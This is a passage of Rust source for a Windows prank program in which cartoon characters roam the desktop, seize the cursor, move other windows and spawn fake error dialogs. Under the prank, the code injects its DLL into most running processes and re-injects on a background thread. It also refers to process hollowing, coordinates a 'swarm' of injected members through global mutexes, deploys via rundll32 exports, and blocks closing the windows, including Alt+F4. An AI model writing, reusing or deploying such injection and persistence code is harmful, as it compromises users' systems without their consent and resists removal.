                    let name = String::from_utf16_lossy(&e.szExeFile);
                    let name = name.trim_end_matches('\0').to_ascii_lowercase();
                    if !NO_INJECT.contains(&name.as_str()) {
                        if inject_pid(e.th32ProcessID) { ok += 1; }
                    }
                }
            }
            if Process32NextW(snap, &mut e) == 0 { break; }
        }
    }
    CloseHandle(snap);
    ok
}

pub unsafe fn start_sweep_thread() {
    let t = CreateThread(core::ptr::null_mut(), 0, sweep_thread as usize,
        core::ptr::null_mut(), 0, core::ptr::null_mut());
    if !t.is_null() { CloseHandle(t); }
}

/// Fire a desktop-goose activity from Idle. The mischief timer picks one
/// at random from the character's `gags` list (see `registry.rs`).
unsafe fn fire_gag(app: &mut App, gag: Gag) {
    match gag {
        Gag::StealCursor => {
            app.state = State::StealCursor { t: 5.0 };
            app.say("mouse privileges: revoked");
        }
        Gag::DragWindow => {
            if let Some(target) = find_drag_target() {
                app.state = State::DragWindow { t: 6.0, target,
                    dir: if rnd() < 0.5 { -1.0 } else { 1.0 } };
                app.say("let me help you organize");
            } else {
                app.state = State::CarryNote { t: 5.0 };
            }
        }
        Gag::CarryNote => {
            app.state = State::CarryNote { t: 5.0 };
            app.say("important memo");
        }
        Gag::ShowPicture => {
            spawn_picture();
            app.state = State::ShowPicture { t: 2.2 };
            app.say("behold!!");
        }
        Gag::Conga => {
            CONGA_T = 16.0;
            app.say("CONGA!!");
            dlog("conga: go");
        }
        Gag::ErrorDialog => {
            spawn_error_dialog();
            app.state = State::Idle { t: 2.0 };
            app.say("uh oh");
            dlog("err: spawn");
        }
        Gag::Chase => {
            app.state = State::Chase { t: 7.0 };
            app.say("follow me!!");
            dlog("chase: go");
        }
        Gag::Dash => {
            let mut dx = rnd() * 2.0 - 1.0;
            let mut dy = rnd() * 2.0 - 1.0;
            let len = (dx * dx + dy * dy).sqrt().max(0.001);
            dx /= len; dy /= len; // any angle, incl. diagonals
            app.state = State::Dash { t: 4.0 + rnd() * 4.0, dx, dy };
            dlog("dash: go");
            app.say("i am SO fast");
        }
        Gag::Bombing => {
            app.state = State::Bombing { t: 2.4 };
            app.say("BOMBARDILOOO");
        }
        Gag::Confetti => {
            spawn_confetti(app.x, app.y + 60.0);
            app.state = State::Solo { t: 3.0, next: 0.0 };
            app.say("party!!");
            dlog("confetti: drop");
        }
    }
}

unsafe fn frame(hwnd: HWND) {
    let app = match app_of(hwnd) {
        Some(a) => a,
        None => return,
    };
    let dt = 0.033;
    tick_notes(dt);
    tick_bombs(dt);
    tick_pictures(dt);
    // staged rollout + audio health run on the first character's timer
    if app.kind as usize == 0 {
        let due = 1 + (GetTickCount().wrapping_sub(ROLLOUT_T0) / (ROLLOUT_SECS * 1000)) as usize;
        while ROLLOUT_DONE < due.min(ROLLOUT_ORDER.len()) {
            create_buddy(ROLLOUT_ORDER[ROLLOUT_DONE]);
            ROLLOUT_DONE += 1;
        }
        audio_health(dt);
    }

    // honor the kill file (checked every ~2s)
    app.kill_check += 1;
    if app.kill_check >= 60 {
        app.kill_check = 0;
        if std::path::Path::new(KILL_FILE).exists() {
            // do NOT delete: every member must observe it; a fresh
            // `--deploy` clears it as the reset point
            DestroyWindow(hwnd);
            return;
        }
    }
    app.prev_x = app.x;

    // blinking
    app.blink_t -= dt;
    if app.blinking > 0.0 {
        app.blinking -= dt;
        if app.blinking <= 0.0 { app.blinking = 0.0; }
    } else if app.blink_t <= 0.0 {
        app.blinking = 0.14;
        app.blink_t = 2.2 + rnd() * 3.0;
    }

    // bubble ttl
    if let Some((_, ttl)) = &mut app.bubble {
        *ttl -= dt;
        if *ttl <= 0.0 { app.bubble = None; }
    }

    // relax toward rest pose
    app.sx += (1.0 - app.sx) * 0.15;
    app.sy += (1.0 - app.sy) * 0.15;
    app.angry += (0.0 - app.angry) * 0.08;
    app.bat_angle += (25.0 - app.bat_angle) * 0.1;

    let mut tung_step = false;
    let mut tung_pitch = app.kind.voice().0;
    // mischief countdown is wall-time (any state), so gags keep a steady
    // cadence even though characters spend most of their time walking
    app.mischief_t -= dt;

    match app.state {
        State::Idle { t } => {
            let t = t - dt;
            app.tilt = (app.idle_total * 2.0).sin() * 2.0;
            app.idle_total += dt;
            // desktop-goose mischief timer: drag a window, steal the cursor,
            // or drop a note
            if app.mischief_t <= 0.0 {
                app.mischief_t = 60.0 + rnd() * 120.0;
                let gags = app.kind.gags();
                let gag = gags[(rnd() * gags.len() as f32) as usize % gags.len()];
                dlog(&format!("mischief: gag {:?}", gag));
                fire_gag(app, gag);
            } else
            if app.idle_total > 210.0 {
                app.idle_total = 0.0;
                app.state = State::Stare { t: 0.0, phase: 0 };
            } else if t <= 0.0 {
                let r = rnd();
                if r < 0.60 {
                    // 70% of walks head back toward this character's home
                    // lane so the three don't cluster into one spot
                    let homeward = (app.home_x - app.x).signum();
                    let dir = if rnd() < 0.7 { homeward }
                        else if rnd() < 0.5 { -1.0 } else { 1.0 };
                    app.state = State::Walk { t: 3.0 + rnd() * 6.0, dir };
                } else if r < 0.68 {
                    app.state = State::Sleep { t: 12.0 + rnd() * 10.0 };
                    app.say("zzz...");
                } else {
                    app.state = State::Idle { t: 1.0 + rnd() * 3.0 };
                }
            } else {
                app.state = State::Idle { t };
            }
        }
        State::Walk { t, dir } => {
            let t = t - dt;
            app.idle_total = 0.0;
            app.x += dir * app.kind.walk_speed() * dt;
            app.face_left = dir < 0.0;
            app.walk_phase += dt * 9.0;
            if app.kind.flies() {
                // flies: ease toward cruising altitude with a gentle bob
                let target = app.alt + (app.walk_phase * 0.7).sin() * 9.0;
                app.y += (target - app.y) * (3.0 * dt).min(1.0);
            }
            app.step_t -= dt;
            if app.step_t <= 0.0 {
                // sfx removed: music + explosion + dash only
                app.step_t = 0.42;
            }
            if app.x < 60.0 || app.x > app.screen_w - 60.0 {
                if rnd() < 0.25 {
                    app.state = State::Runaway { t: 15.0, dir: if app.x < 60.0 { -1.0 } else { 1.0 } };
                    app.say("brb");
                } else {
                    app.state = State::Walk { t: 2.0 + rnd() * 4.0, dir: -dir };
                }
            } else if t <= 0.0 {
                app.state = State::Idle { t: 1.0 + rnd() * 2.0 };
            } else {
                app.state = State::Walk { t, dir };
            }
        }
        State::Poke { t } => {
            let t = t - dt;
            app.tilt = (t * 42.0).sin() * 9.0 * (t / 0.9).max(0.0);
            app.angry = 1.0;
            app.sx = 1.0 + (t * 26.0).sin().abs() * 0.06;
            if t <= 0.0 {
                app.state = State::Idle { t: 0.8 };
            } else {
                app.state = State::Poke { t };
            }
        }
        State::Grab => {
            let mut c = POINT { x: 0, y: 0 };
            GetCursorPos(&mut c);
            let tx = c.x as f32 - app.grab_off.0;
            app.x += (tx - app.x) * 0.35;
            app.y += ((c.y as f32 - app.grab_off.1) - app.y) * 0.35;
            app.vx = (app.x - app.prev_x) / dt;
            app.tilt = (app.vx * 0.25).clamp(-30.0, 30.0);
            app.sy = 1.14; // dangle stretch
        }
        State::Fall => {
            app.vy += 2100.0 * dt;
            app.y += app.vy * dt;
            app.x += app.vx * 0.4 * dt;
            app.tilt *= 0.97;
            if app.y >= app.ground {
                app.y = app.ground;
                let impact = app.vy;
                app.vy = -app.vy * 0.42;
                app.sy = 0.65; app.sx = 1.30;
                // sfx removed: music + explosion + dash only
                if impact < 900.0 || app.vy.abs() < 130.0 {
                    app.state = State::Landed { t: 0.5 };
                    app.vy = 0.0;
                }
            }
        }
        State::Landed { t } => {
            let t = t - dt;
            app.tilt *= 0.85;
            if t <= 0.0 { app.state = State::Idle { t: 0.6 }; }
            else { app.state = State::Landed { t }; }
        }
        State::Solo { t, next } => {
            let t = t - dt;
            let mut next = next - dt;
            app.sy = 1.0 + (t * 14.0).sin().abs() * 0.12;
            if next <= 0.0 {
                // sfx removed: music + explosion + dash only
                next = 0.09 + (t / 4.0).max(0.0) * 0.16;
            }
            if t <= 0.0 {
                app.state = State::Idle { t: 1.0 };
                app.say("tung tung tung sahur!");
            } else {
                app.state = State::Solo { t, next };
            }
        }
        State::Stare { t, phase } => {
            let t = t - dt;
            let center = app.screen_w / 2.0;
            match phase {
                0 => { // walk to the middle of the screen
                    let d = center - app.x;
                    if d.abs() < 30.0 {
                        app.state = State::Stare { t: 5.0, phase: 1 };
                        app.say("i see you");
                    } else {
                        let dir = d.signum();
                        app.x += dir * 35.0 * dt;
                        app.walk_phase += dt * 7.0;
                        app.tilt = dir * 3.0;
                        app.step_t -= dt;
                        if app.step_t <= 0.0 { app.step_t = 0.5; }
                        app.state = State::Stare { t, phase: 0 };
                    }
                }
                1 => { // stare into the user's soul
                    let z = 1.0 + (5.0 - t).max(0.0) * 0.006;
                    app.sx = z; app.sy = z;
                    if t <= 0.0 {
                        app.state = State::Idle { t: 1.0 };
                        app.say("...tung.");
                    } else {
                        app.state = State::Stare { t, phase: 1 };
                    }
                }
                _ => unreachable!(),
            }
        }
        State::Escalate => {
            // it was ignored three times. it is coming.
            let center = app.screen_w / 2.0;
            let d = center - app.x;
            app.angry = 1.0;
            app.bat_angle += (-115.0 - app.bat_angle) * 0.06; // raise the bat
            if d.abs() > 24.0 {
                let dir = d.signum();
                app.x += dir * 26.0 * dt; // slow, deliberate steps
                app.walk_phase += dt * 5.0;
                app.tilt = dir * 2.0;
                app.step_t -= dt;
                if app.step_t <= 0.0 { app.step_t = 0.55; }
                app.state = State::Escalate;
            } else {
                app.state = State::Bonk { t: 0.8 };
                // sfx removed: music + explosion + dash only
                app.say("TUNG!!!");
                app.bother = 0;
            }
        }
        State::Bonk { t } => {
            let t = t - dt;
            app.angry = 1.0;
            app.sx = 1.0 + (t * 30.0).sin().abs() * 0.15;
            app.bat_angle = -115.0;
            if t <= 0.0 {
                app.state = State::Idle { t: 1.5 };
                app.bat_angle = 25.0;
            } else {
                app.state = State::Bonk { t };
            }
        }
        State::Runaway { t, dir } => {
            let t = t - dt;
            app.face_left = dir < 0.0;
            if t > 3.0 { // sprint off screen
                app.x += dir * 480.0 * dt;
                app.walk_phase += dt * 16.0;
                app.tilt = dir * 8.0;
                app.step_t -= dt;
                if app.step_t <= 0.0 { tung_step = true; app.step_t = 0.16; }
            }
            if t <= 0.0 {
                app.x = if dir > 0.0 { 60.0 } else { app.screen_w - 60.0 };
                app.state = State::Idle { t: 0.5 };
                app.say("im back :)");
            } else {
                app.state = State::Runaway { t, dir };
            }
        }
        State::Flip { t } => {
            let t = t - dt;
            app.tilt = t * 450.0;
            app.y = app.ground - (1.0 - (t / 0.9)).abs() * 90.0;
            if t <= 0.0 {
                app.tilt = 0.0;
                app.y = app.ground;
                app.state = State::Landed { t: 0.4 };
                // sfx removed: music + explosion + dash only
            } else {
                app.state = State::Flip { t };
            }
        }
        State::Sleep { t } => {
            let t = t - dt;
            app.tilt = (t * 1.5).sin() * 1.0;
            if t <= 0.0 { app.state = State::Idle { t: 1.0 }; }
            else { app.state = State::Sleep { t }; }
        }
        State::StealCursor { t } => {
            let t = t - dt;
            // walk toward the cursor; once "holding" it, drag it along
            let mut c = POINT { x: 0, y: 0 };
            GetCursorPos(&mut c);
            let dx = c.x as f32 - app.x;
            let dy = c.y as f32 - (app.y - 120.0);
            let dist = (dx * dx + dy * dy).sqrt();
            app.face_left = dx < 0.0;
            if dist > 50.0 {
                app.x += dx.signum() * app.kind.walk_speed() * 1.4 * dt;
                app.walk_phase += dt * 10.0;
            } else {
                // captured: cursor rides above the character while it wanders
                app.x += ((t * 3.0).sin() * app.kind.walk_speed()) * dt;
                app.walk_phase += dt * 10.0;
                SetCursorPos(app.x as i32, (app.y - 120.0) as i32);
            }
            app.x = app.x.clamp(60.0, app.screen_w - 60.0);
            if t <= 0.0 {
                app.say("you may have it back");
                app.state = State::Idle { t: 1.0 };
            } else {
                app.state = State::StealCursor { t };
            }
        }
        State::DragWindow { t, target, dir } => {
            let t = t - dt;
            app.x += dir * 40.0 * dt; // slow, "helpful" shuffle
            app.face_left = dir < 0.0;
            app.walk_phase += dt * 6.0;
            app.x = app.x.clamp(60.0, app.screen_w - 60.0);
            // keep the window's edge pinned to the character's side
            let mut r = RECT { left: 0, top: 0, right: 0, bottom: 0 };
            if GetWindowRect(target, &mut r) != 0 {
                let w = r.right - r.left;
                let x = if dir > 0.0 { app.x as i32 + 50 } else { app.x as i32 - 50 - w };
                SetWindowPos(target, core::ptr::null_mut(), x, r.top, 0, 0,
                    SWP_NOSIZE | SWP_NOACTIVATE | SWP_NOZORDER);
            }
            if t <= 0.0 {
                app.say("there. better.");
                app.state = State::Idle { t: 1.0 };
            } else {
                app.state = State::DragWindow { t, target, dir };
            }
        }
        State::CarryNote { t } => {
            let t = t - dt;
            app.x += ((t * 2.0).sin()) * 25.0 * dt;
            app.walk_phase += dt * 7.0;
            app.x = app.x.clamp(60.0, app.screen_w - 60.0);
            if app.carry.is_null() {
                app.carry = spawn_note(app.kind, (app.x + 60.0) as i32, (app.y - 220.0) as i32);
            } else {
                // note trails above and slightly behind
                SetWindowPos(app.carry, core::ptr::null_mut(),
                    (app.x + 55.0) as i32, (app.y - 225.0) as i32, 0, 0,
                    SWP_NOSIZE | SWP_NOACTIVATE | SWP_NOZORDER);
            }
            if t <= 0.0 {
                // drop it: leave the note lying on the desktop (NOTES ticks
                // its lifetime out; clicks dismiss it too)
                app.carry = core::ptr::null_mut();
                app.say("read it later. or not.");
                app.state = State::Idle { t: 1.0 };
            } else {
                app.state = State::CarryNote { t };
            }
        }

        State::Bombing { t } => {
            let t = t - dt;
            // bomber steadies its approach: level altitude, slight shudder
            app.y += (app.alt - app.y) * (4.0 * dt).min(1.0);
            app.tilt = (t * 30.0).sin() * 2.0;
            app.x = app.x.clamp(80.0, app.screen_w - 80.0);
            if app.carry.is_null() {
                app.carry = spawn_bomb(app.x, app.y + 70.0);
                dlog("bomb: released");
                // sfx removed: music + explosion + dash only
            } else {
                SetWindowPos(app.carry, core::ptr::null_mut(),
                    (app.x - 22.0) as i32, (app.y + 40.0) as i32, 0, 0,
                    SWP_NOSIZE | SWP_NOACTIVATE | SWP_NOZORDER);
            }
            if t <= 0.0 {
                // release: the BOMBS registry animates the fall from here
                release_bomb(app.carry);
                app.carry = core::ptr::null_mut();
                app.say("target acquired");
                app.state = State::Walk { t: 4.0 + rnd() * 4.0,
                    dir: if rnd() < 0.5 { -1.0 } else { 1.0 } };
            } else {
                app.state = State::Bombing { t };
            }
        }

        State::Dash { t, dx, dy } => {
            let t = t - dt;
            // full-screen sprint: constant velocity, bounce off the edges
            let speed = 620.0;
            app.x += dx * speed * dt;
            app.y += dy * speed * dt;
            app.face_left = dx < 0.0;
            app.walk_phase += dt * 22.0;
            app.tilt = dx * 10.0;
            // stretch along the dominant axis for a zip effect
            if dx.abs() > dy.abs() { app.sx = 1.28; app.sy = 0.82; }
            else { app.sx = 0.82; app.sy = 1.28; }
            app.step_t -= dt;
            if app.step_t <= 0.0 {
                tung_step = true; // rapid sneaker squeaks
                tung_pitch = 2.3;
                app.step_t = 0.16;
            }
            let mut dx = dx;
            let mut dy = dy;
            if app.x < 70.0 { app.x = 70.0; dx = -dx; }
            if app.x > app.screen_w - 70.0 { app.x = app.screen_w - 70.0; dx = -dx; }
            if app.y < 190.0 { app.y = 190.0; dy = -dy; } // keep sprite visible
            if app.y > app.ground { app.y = app.ground; dy = -dy; }
            if t <= 0.0 {
                // sprint over: tumble out of the air back to the ground
                app.vx = dx * 260.0;
                app.vy = -140.0;
                app.state = State::Fall;
                app.say("*sneaker squeak*");
            } else {
                app.state = State::Dash { t, dx, dy };
            }
        }

        State::ShowPicture { t } => {
            let t = t - dt;
            // presenting pose: proud little bounce while the picture slides in
            app.sy = 1.0 + (t * 16.0).sin().abs() * 0.07;
            app.tilt = (t * 9.0).sin() * 7.0;
            if t <= 0.0 {
                app.state = State::Idle { t: 1.0 };
            } else {
                app.state = State::ShowPicture { t };
            }
        }

        State::Chase { t } => {
            let t = t - dt;
            // follow the real cursor around without grabbing it
            let mut c = POINT { x: 0, y: 0 };
            GetCursorPos(&mut c);
            let (tx, ty) = (c.x as f32, c.y as f32);
            let dx = tx - app.x;
            let dy = ty - app.y;
            let dist = (dx * dx + dy * dy).sqrt().max(0.001);
            if dist > 70.0 {
                let sp = app.kind.walk_speed() * 1.7;
                app.x += dx / dist * sp * dt;
                app.y += dy / dist * sp * dt;
                app.face_left = dx < 0.0;
                app.walk_phase += dt * 11.0;
            }
            app.y = app.y.clamp(170.0, app.ground);
            app.tilt = (t * 9.0).sin() * 4.0;
            if t <= 0.0 {
                app.state = State::Idle { t: 1.0 };
            } else {
                app.state = State::Chase { t };
            }
        }
    }

    // global gag overrides: while active they drive positions directly and
    // stomp whatever the per-character state machine produced this frame
    if RIOT_T > 0.0 {
        RIOT_T -= dt;
        riot_drive(app, dt);
    } else if CONGA_T > 0.0 {
        CONGA_T -= dt;
        CONGA_EL += dt;
        conga_drive(app);
    }

    if tung_step { play_tung(tung_pitch, 0.9); }

    // render + move window
    let g = GFX;
    if !g.is_null() {
        // the DIB is shared by all buddy windows: clear it or every window
        // presents the composite of all characters drawn before it
        let dib = DIB_BITS as *mut u32;
        for i in 0..(W as usize * H as usize) { *dib.add(i) = 0; }
        let (_, sw, sh) = app.kind.sprite();
        draw_character(g, app, SPRITES[app.kind as usize], sw, sh);
        draw_bubble(g, app);
        if matches!(app.state, State::Sleep { .. }) {
            draw_text(g, "z z z", W as f32 / 2.0 + 30.0, 40.0, 16.0, argb(140, 90, 60, 40));
        }
        present(hwnd);
    }

    let topmost = (-1isize) as *mut c_void; // HWND_TOPMOST
    SetWindowPos(hwnd, topmost,
        (app.x - W as f32 / 2.0) as i32, (app.y - H as f32) as i32, 0, 0,
        SWP_NOSIZE | SWP_NOACTIVATE);
}

// -------------------------------------------------------------- window  ----

unsafe extern "system" fn wndproc(hwnd: HWND, msg: u32, wp: usize, lp: isize) -> isize {
    match msg {
        WM_CLOSE => 0,                                   // no.
        WM_SYSCOMMAND if wp & 0xFFF0 == SC_CLOSE => 0,  // also no (alt+f4)
        WM_QUERYENDSESSION => 1,                         // real shutdown is fine
        WM_TIMER => { frame(hwnd); 0 }
        WM_LBUTTONDOWN => {
            if let Some(app) = app_of(hwnd) {
                let mut c = POINT { x: 0, y: 0 };
                GetCursorPos(&mut c);
                SetCapture(hwnd);
                app.grab_off = (c.x as f32 - app.x, c.y as f32 - app.y);
                if matches!(app.state, State::Sleep { .. }) {
                    app.state = State::Poke { t: 0.9 };
                    app.say("HEY. i was sleeping");
                    // sfx removed: music + explosion + dash only
                }
            }
            0
        }
        WM_MOUSEMOVE => {
            // only drag while the button is actually held — without this the
            // character chased any cursor passing over it
            if wp & 0x0001 /* MK_LBUTTON */ != 0 {
                if let Some(app) = app_of(hwnd) {
                    let mut c = POINT { x: 0, y: 0 };
                    GetCursorPos(&mut c);
                    let moved = ((c.x as f32 - app.x - app.grab_off.0).powi(2)
                        + (c.y as f32 - app.y - app.grab_off.1).powi(2)).sqrt();
                    if !matches!(app.state, State::Grab | State::Fall | State::Landed { .. }) && moved > 8.0 {
                        app.state = State::Grab;
                        app.vx = 0.0; app.vy = 0.0;
                    }
                }
            }
            0
        }
        WM_LBUTTONUP => {
            if let Some(app) = app_of(hwnd) {
                let _ = ReleaseCapture();
                if matches!(app.state, State::Grab) {
                    app.vy = 60.0;
                    if app.y < app.ground - 4.0 {
                        app.state = State::Fall;
                    } else {
                        app.state = State::Landed { t: 0.3 };
                        // sfx removed: music + explosion + dash only
                    }
                } else if matches!(app.state, State::Idle { .. } | State::Walk { .. } | State::Poke { .. }) {
                    app.bother += 1;
                    if app.bother >= 3 {
                        if rnd() < 0.5 {
                            // they've had enough as a GROUP: scatter + sneak back
                            RIOT_T = 24.0;
                            app.bother = 0;
                            app.say("MOB!!");
                            dlog("riot: go");
                            // sfx removed: music + explosion + dash only
                        } else {
                            app.state = State::Escalate;
                            app.say("you ignored me...");
                        }
                    } else {
                        app.state = State::Poke { t: 0.9 };
                        app.say(pick(app.kind.poke_lines()));
                        // sfx removed: music + explosion + dash only
                    }
                }
            }
            0
        }
        WM_LBUTTONDBLCLK => {
            if let Some(app) = app_of(hwnd) {
                if !matches!(app.state, State::Escalate | State::Bonk { .. }) {
                    app.state = State::Solo { t: 4.0, next: 0.0 };
                    app.say(app.kind.hello());
                }
            }
            0
        }
        WM_RBUTTONUP => {
            let mut c = POINT { x: 0, y: 0 };
            GetCursorPos(&mut c);
            let menu = CreatePopupMenu();
            let m1 = wstr("Run away");
            let m2 = wstr("Do a flip");
            let m3 = wstr("Nap");
            let m4 = wstr("Leave this PC");
            AppendMenuW(menu, 0, 1, m1.as_ptr());
            AppendMenuW(menu, 0, 2, m2.as_ptr());
            AppendMenuW(menu, 0, 3, m3.as_ptr());
            AppendMenuW(menu, 0, 4, m4.as_ptr());
            SetForegroundWindow(hwnd);
            let sel = TrackPopupMenu(menu, 0x0102 /*TPM_RIGHTBUTTON|TPM_RETURNCMD*/,
                c.x, c.y, 0, hwnd, core::ptr::null());
            if let Some(app) = app_of(hwnd) {
                match sel {
                    1 => {
                        app.state = State::Runaway { t: 15.0, dir: if app.x < app.screen_w / 2.0 { -1.0 } else { 1.0 } };
                        app.say("bye lol");
                    }
                    2 => {
                        app.state = State::Flip { t: 0.9 };
                        app.y = app.ground;
                    }
                    3 => {
                        app.state = State::Sleep { t: 25.0 };
                        app.say("zzz...");
                    }
                    4 => {
                        // "you cannot leave"
                        app.bother += 1;
                        if app.bother >= 3 {
                            app.state = State::Escalate;
                            app.say("you cannot leave.");
                        } else {
                            app.say("you cannot leave.");
                            app.state = State::Poke { t: 0.6 };
                        }
                    }
                    _ => {}
                }
            }
            0
        }
        WM_DESTROY => {
            WINDOWS_LEFT -= 1;
            if WINDOWS_LEFT <= 0 { PostQuitMessage(0); }
            0
        }
        _ => DefWindowProcW(hwnd, msg, wp, lp),
    }
}

const ROLLOUT_SECS: u32 = 120; // one more character this often
static mut ROLLOUT_T0: u32 = 0;      // GetTickCount at buddy start
static mut ROLLOUT_DONE: usize = 0;  // kinds created so far
static mut ROLLOUT_ORDER: [Kind; CHARACTERS.len()] = [Kind::Sahur; CHARACTERS.len()];
static mut ROLL_INST: HWND = core::ptr::null_mut();
static mut ROLL_SW: f32 = 0.0;
static mut ROLL_GROUND: f32 = 0.0;

/// Build the rollout order from the `rollout` slots in the character table:
/// First/Second/Third are fixed, Shuffled characters are randomized per run.
unsafe fn rollout_order_init() {
    let mut fixed: [Option<Kind>; 3] = [None, None, None];
    let mut tail: Vec<Kind> = Vec::new();
    for def in CHARACTERS {
        match def.rollout {
            RolloutSlot::First => fixed[0] = Some(def.kind),
            RolloutSlot::Second => fixed[1] = Some(def.kind),
            RolloutSlot::Third => fixed[2] = Some(def.kind),
            RolloutSlot::Shuffled => tail.push(def.kind),
        }
    }
    let mut i = tail.len() - 1;
    while i > 0 {
        let j = (rnd() * (i + 1) as f32) as usize;
        let t = tail[i]; tail[i] = tail[j]; tail[j] = t;
        i -= 1;
    }
    let mut idx = 0;
    for k in 0..3 {
        if let Some(kind) = fixed[k] { ROLLOUT_ORDER[idx] = kind; idx += 1; }
    }
    for kind in tail { ROLLOUT_ORDER[idx] = kind; idx += 1; }
}

/// Create one character window (class + window + App + timer). Called for
/// the first rollout character at buddy start and for the rest by the staged rollout.
unsafe fn create_buddy(kind: Kind) {
    let inst = ROLL_INST;
    let sw = ROLL_SW;
    let ground = ROLL_GROUND;
    let class_name = kind.class();
    let class = WNDCLASSW {
        style: CS_DBLCLKS,
        lpfnWndProc: wndproc,
        cbClsExtra: 0, cbWndExtra: 0,
        hInstance: inst, hIcon: core::ptr::null_mut(),
        hCursor: core::ptr::null_mut(),
        hbrBackground: core::ptr::null_mut(),
        lpszMenuName: core::ptr::null(),
        lpszClassName: class_name.as_ptr(),
    };
    if RegisterClassW(&class) == 0 && GetLastError() != 1410 /* ERROR_CLASS_ALREADY_EXISTS */ {
        dlog(&format!("buddy: RegisterClassW failed err={}", GetLastError()));
        return;
    }

    let title = wstr("sahur");
    let hwnd = CreateWindowExW(
        WS_EX_LAYERED | WS_EX_TOOLWINDOW | WS_EX_TOPMOST,
        class_name.as_ptr(), title.as_ptr(),
        WS_POPUP | WS_VISIBLE,
        0, 0, W, H,
        core::ptr::null_mut(), core::ptr::null_mut(), inst, core::ptr::null_mut(),
    );
    if hwnd.is_null() { dlog(&format!("buddy: CreateWindowExW failed err={}", GetLastError())); return; }
    let lanes = CHARACTERS.len() as f32;
    let x = sw * ((kind as usize as f32 + 0.5) / lanes + (rnd() - 0.5) * 0.06);
    let alt = 440.0; // the flyers cruise near the top of the screen
    let app = Box::into_raw(Box::new(App {
        kind,
        x, y: if kind.flies() { alt } else { ground },
        vx: 0.0, vy: 0.0,
        prev_x: x,
        face_left: false,
        state: State::Idle { t: 1.0 },
        walk_phase: 0.0,
        step_t: 0.0,
        blink_t: 2.0 + rnd() * 3.0,
        blinking: 0.0,
        bubble: Some((kind.hello().into(), 3.0)),
        bother: 0,
        grab_off: (0.0, 0.0),
        tilt: 0.0,
        sx: 1.0, sy: 1.0,
        bat_angle: 25.0,
        angry: 0.0,
        idle_total: 0.0,
        ground,
        screen_w: sw,
        alt,
        home_x: sw * ((kind as usize as f32) + 0.5) / lanes,
        kill_check: 0,
        mischief_t: 40.0 + rnd() * 60.0,
        carry: core::ptr::null_mut(),
    }));
    SetWindowLongPtrW(hwnd, -21 /* GWLP_USERDATA */, app as isize);
    WINDOWS_LEFT += 1;
    SetTimer(hwnd, 1, 33, 0);
    dlog(&format!("rollout: {} up", kind as usize));
}

unsafe fn run_buddy() {
    // master-only: periodic re-injection on a background thread (never the
    // UI thread — see sweep_thread)
    start_sweep_thread();
    let inst = GetModuleHandleW(core::ptr::null());
    if !render_init() { dlog("buddy: render_init FAILED"); return; }
    sound_init();

    let (sw, ground) = work_area();

    // STAGED ROLLOUT: one character now, one more every ROLLOUT_SECS —
    // the rest are created on demand from frame() (ALL[0]'s timer drives it)
    ROLL_INST = inst;
    ROLL_SW = sw;
    ROLL_GROUND = ground;
    rollout_order_init();
    ROLLOUT_T0 = GetTickCount();
    create_buddy(ROLLOUT_ORDER[0]);
    ROLLOUT_DONE = 1;
    if WINDOWS_LEFT == 0 { return; }

    let mut msg = MSG {
        hwnd: core::ptr::null_mut(), message: 0, wparam: 0, lparam: 0,
        time: 0, pt: POINT { x: 0, y: 0 }, private: 0, pad: 0,
    };
    while GetMessageW(&mut msg, core::ptr::null_mut(), 0, 0) > 0 {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
}

// ------------------------------------------------- swarm + hollowing  ----

// per-SESSION mutexes: every interactive session gets its own swarm, with
// its own master election, hollow pool and character windows. (v4: renamed
// to drop stale handles from the single-master v3 build.)
const MASTER_MUTEX: &str = r"Global\SahurMaster4_s";
const SWARM_MUTEX: &str = r"Global\SahurSwarm4_s";
const WAIT_ABANDONED: u32 = 0x0000_0080;
const ERROR_ALREADY_EXISTS: u32 = 183;

unsafe fn exe_path() -> Vec<u16> {
    let mut buf = vec![0u16; 1024];
    let n = GetModuleFileNameW(core::ptr::null_mut(), buf.as_mut_ptr(), 1024) as usize;
    buf.truncate(n);
    buf
}

/// True when this DLL was loaded by rundll32 (our loader entry points,
/// DeploySystem/Deploy). Those hosts must never self-start members from
/// DllMain — the loader process exits when the export returns, and a
/// transient member winning mastership would cause churn.
pub unsafe fn host_is_rundll32() -> bool {
    let p = exe_path();
    let s: Vec<u8> = p.iter().filter(|c| **c != 0).map(|c| *c as u8).collect();
    let s = String::from_utf8_lossy(&s).to_ascii_lowercase();
    s.ends_with("rundll32.exe")
}



/// Default mode (also the mode hollowed members start in): race for the
/// master mutex. Winner runs the visible buddy; losers sleep in a wait loop
/// and take over if the master dies (abandoned mutex).
pub unsafe fn run_swarm() { run_swarm_eligible(true) }

/// member exit: unmap the payload DLL from this host (refcount 1 -> 0) and
/// terminate the thread atomically. Without this, an injected host that
/// observed the kill file keeps the DLL image mapped forever — later
/// LoadLibraryA calls only refcount and DllMain never runs again, so
/// redeploys could not revive a session without recycling its processes.
/// In the exe (statically linked) the module is the exe itself; freeing it
/// is a no-op and ExitThread ends the process normally.
unsafe fn exit_member() {
    let mut h: *mut c_void = core::ptr::null_mut();
    const GMHEX_FROM_ADDRESS: u32 = 0x4;
    const GMHEX_UNCHANGED_REFCOUNT: u32 = 0x2;
    if GetModuleHandleExW(GMHEX_FROM_ADDRESS | GMHEX_UNCHANGED_REFCOUNT,
        exit_member as *const c_void, &mut h) != 0 && !h.is_null() {
        // wait for the sweep thread to leave the image before unmapping —
        // it polls DYING every 100 ms; cap at 10 s in case it is stuck in
        // a slow remote LoadLibraryA
        DYING = true;
        let t0 = GetTickCount();
        while SWEEP_ALIVE && GetTickCount().wrapping_sub(t0) < 10_000 {
            Sleep(25);
        }
        Sleep(100); // let its final ret clear the image
        FreeLibraryAndExitThread(h, 0);
    }
    ExitThread(0);
}

/// Full member when `can_master`: elects/renders like the injected hosts.
/// Dormant member otherwise (injected into a non-active session): holds
/// swarm presence and honors the kill file, but never renders — buddy
/// windows created outside the interactive session would be invisible.
unsafe fn run_swarm_eligible(can_master: bool) {
    dlog("swarm: enter");
    // swarm presence marker: held for the life of this member. MUST be
    // closed on every exit — injected hosts (explorer, taskhostw, …)
    // outlive their member thread, and a leaked handle keeps the mutex
    // object alive forever, permanently blocking future `--deploy`s.
    // per-session names: every interactive session gets its own swarm,
    // master election and hollow pool (a session-2 notepad can't render
    // windows on the session-3 desktop, and vice versa)
    let sid = my_session_id();
    let sname = wstr(&format!("{SWARM_MUTEX}{sid}"));
    let swarm = CreateMutexW(core::ptr::null_mut(), 0, sname.as_ptr());
    let leave = |h: *mut c_void| unsafe { CloseHandle(h) };

    if !can_master {
